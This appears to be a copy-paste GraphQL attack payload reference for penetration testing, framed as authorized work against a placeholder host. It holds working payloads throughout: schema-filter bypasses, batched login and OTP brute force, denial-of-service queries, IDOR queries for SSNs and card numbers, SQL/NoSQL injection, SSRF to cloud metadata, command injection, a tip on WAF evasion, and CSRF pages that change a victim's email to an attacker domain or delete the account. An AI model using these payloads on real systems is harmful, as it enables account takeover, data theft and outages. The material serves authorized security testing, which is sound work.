# GraphQL Payload Arsenal — `godmode-graphql`

Exhaustive, copy-paste set for authorized GraphQL testing. DoS and brute-force are genuinely disruptive — cap N to a safe demonstration, coordinate windows, prefer read-only proofs. `SKILL.md` carries the curated subset + methodology. Replace `t.example` with the in-scope host.

---

## 1. Discovery & transports

```text
Endpoints:  /graphql /api/graphql /graphql/console /graphiql /playground /v1/graphql
            /query /gql /graphql/v1 /index.php?graphql  ; websocket /subscriptions /graphql (ws)
Transports: JSON POST ; GET ?query= ; application/x-www-form-urlencoded POST ; ws subprotocol
```
```bash
curl -s https://t.example/graphql -H 'Content-Type: application/json' -d '{"query":"{__typename}"}'
# GET transport (enables CSRF + cache tricks):
curl -s 'https://t.example/graphql?query=%7B__typename%7D'
python3 main.py -d -f -t https://t.example/graphql     # engine fingerprint -> predicts defaults/CVEs
```

## 2. Introspection (full schema)

```graphql
query IntrospectionQuery {
  __schema {
    queryType { name } mutationType { name } subscriptionType { name }
    types { ...FullType }
    directives { name args { ...InputValue } }
  }
}
fragment FullType on __Type {
  kind name fields(includeDeprecated:true){ name args{...InputValue} type{...TypeRef} }
  inputFields{...InputValue} interfaces{...TypeRef} enumValues(includeDeprecated:true){name}
  possibleTypes{...TypeRef}
}
fragment InputValue on __InputValue { name type{...TypeRef} defaultValue }
fragment TypeRef on __Type { kind name ofType{kind name ofType{kind name ofType{kind name}}} }
```
Lightweight probe: `query{__schema{types{name fields{name}}}}`. Single types: `query{__type(name:"User"){fields{name type{name}}}}`.

## 3. Introspection bypass / schema recovery

```text
filter on literal "__schema":
  __schema<newline>   __schema<space>   __schema<comma>   __schema#comment
  aliased: query{q:__schema{types{name}}}
  transport switch: GET ?query=  /  form-encoded POST (filter only models JSON POST)
suggestion leakage ("Did you mean ...?"):
  query{ uses { x } }   -> server suggests real field names -> feed Clairvoyance
```
```bash
clairvoyance -o schema.json https://t.example/graphql -w /path/wordlist.txt
```

## 4. Batching & aliasing (rate-limit / brute-force bypass)

```graphql
# aliasing: N attempts in one operation
mutation {
  a1: login(user:"admin", pass:"p1"){ token }
  a2: login(user:"admin", pass:"p2"){ token }
  a3: login(user:"admin", pass:"p3"){ token }
}
```
```json
// array batching: N operations in one HTTP request
[ {"query":"mutation{login(user:\"admin\",pass:\"p1\"){token}}"},
  {"query":"mutation{login(user:\"admin\",pass:\"p2\"){token}}"} ]
```
Targets: login, OTP/2FA verify, coupon/gift-card redeem, password-reset token guess, email-exists oracle. Automate with BatchQL or Burp Intruder on the alias index. For a true counter race pair with `godmode-race-condition` single-packet.

## 5. Denial of service (bounded, recoverable PoC only)

```graphql
# deep nesting / circular relationship
query { posts { author { posts { author { posts { author { posts { id } } } } } } } }
# alias/field width
query { q1:expensiveField q2:expensiveField q3:expensiveField q4:expensiveField }
# directive overloading (CVE-2024-47614 class — async-graphql)
query { __typename @aa @aa @aa @aa @aa @aa @aa @aa @aa @aa @aa @aa }
# reused named fragments — expensive query planning (Apollo 2025 cluster: CVE-2025-32031/32032/31496/32380)
query { ...f ...f ...f ...f }
fragment f on Query { a:__typename b:__typename c:__typename }
# nested/reused fragment amplification
query { ...a } fragment a on Query { ...b ...b } fragment b on Query { ...c ...c } fragment c on Query { __typename }
```
Report the response-time curve as depth/width grows at modest values; stop before an outage.

## 6. IDOR / BOLA (object checks skip nested resolvers + aliases)

```graphql
query { user(id:1337){ email phone ssn } }                         # direct
query { node(id:"T3JkZXI6MTAwMg=="){ ...on Order {total shippingAddress} } }   # Relay global id
query { me { orders { paymentMethod { cardNumber } } } }           # over-fetch via relation
query { a:user(id:1){email} b:user(id:2){email} c:user(id:3){email} }  # aliased enumeration
mutation { updateUser(id:1337, input:{email:"x"}){ id } }          # mutation BOLA
```
See `godmode-idor` for the object-auth methodology; decode base64 `node` ids to find neighbours.

## 7. Injection through resolver arguments

```graphql
query { users(filter:"' OR 1=1-- -"){id} }                         # SQLi -> godmode-sqli
query { users(orderBy:"(CASE WHEN (1=1) THEN name ELSE id END)"){id} }  # SQLi via sort
query { product(id:"{\"$gt\":\"\"}"){name} }                        # NoSQL (Mongo operator)
query { search(q:"$where: '1==1'"){id} }                            # NoSQL $where
query { fetchUrl(url:"http://169.254.169.254/latest/meta-data/iam/"){body} }  # SSRF -> godmode-ssrf
query { fetchUrl(url:"http://[::ffff:169.254.169.254]/"){body} }    # SSRF IPv6-mapped bypass
query { exec(cmd:"id"){out} }                                       # command injection (rare, custom resolvers)
```
Move payloads into `variables` to dodge inline-literal WAF signatures:
```json
{"query":"query($f:String!){users(filter:$f){id}}","variables":{"f":"' OR 1=1-- -"}}
```

## 8. GraphQL CSRF

```html
<!-- form-encoded POST, cookie-authed, no CSRF token -->
<form action="https://t.example/graphql" method="POST">
  <input name="query" value="mutation{changeEmail(email:&quot;a@attacker.tld&quot;){ok}}">
</form><script>document.forms[0].submit()</script>
```
```html
<!-- GET transport CSRF -->
<img src="https://t.example/graphql?query=mutation%7BdeleteAccount%7Bok%7D%7D">
```

## 9. Tooling

```bash
python3 main.py -d -f -t https://t.example/graphql                  # engine fingerprint
clairvoyance -o schema.json https://t.example/graphql -w w.txt # schema w/o introspection
python3 graphql-cop.py -t https://t.example/graphql -o json              # batching/introspection/suggestions/DoS audit
# InQL v6 (Burp): generate operations, Points-of-Interest, Schema Bruteforcer, Batch Queries; authz still tested manually with a second token
# BatchQL: batching & CSRF checks
```

## 10. Triage decision table

| Observation | Meaning | Next |
|---|---|---|
| `__schema` returns types | introspection ON | dump full schema (InQL) |
| introspection blocked | filter present | §3 bypasses + suggestion leakage |
| "Did you mean 'users'?" | suggestions ON | Clairvoyance recovery |
| array of queries accepted | batching ON | §4 rate-limit bypass |
| GET `?query=` works | GET transport | CSRF + cache tricks |
| nested query → many backend calls | no cost/depth limit | §5 DoS curve |
| `user(id:other)` returns data | BOLA | §6 prove one benign field, stop |
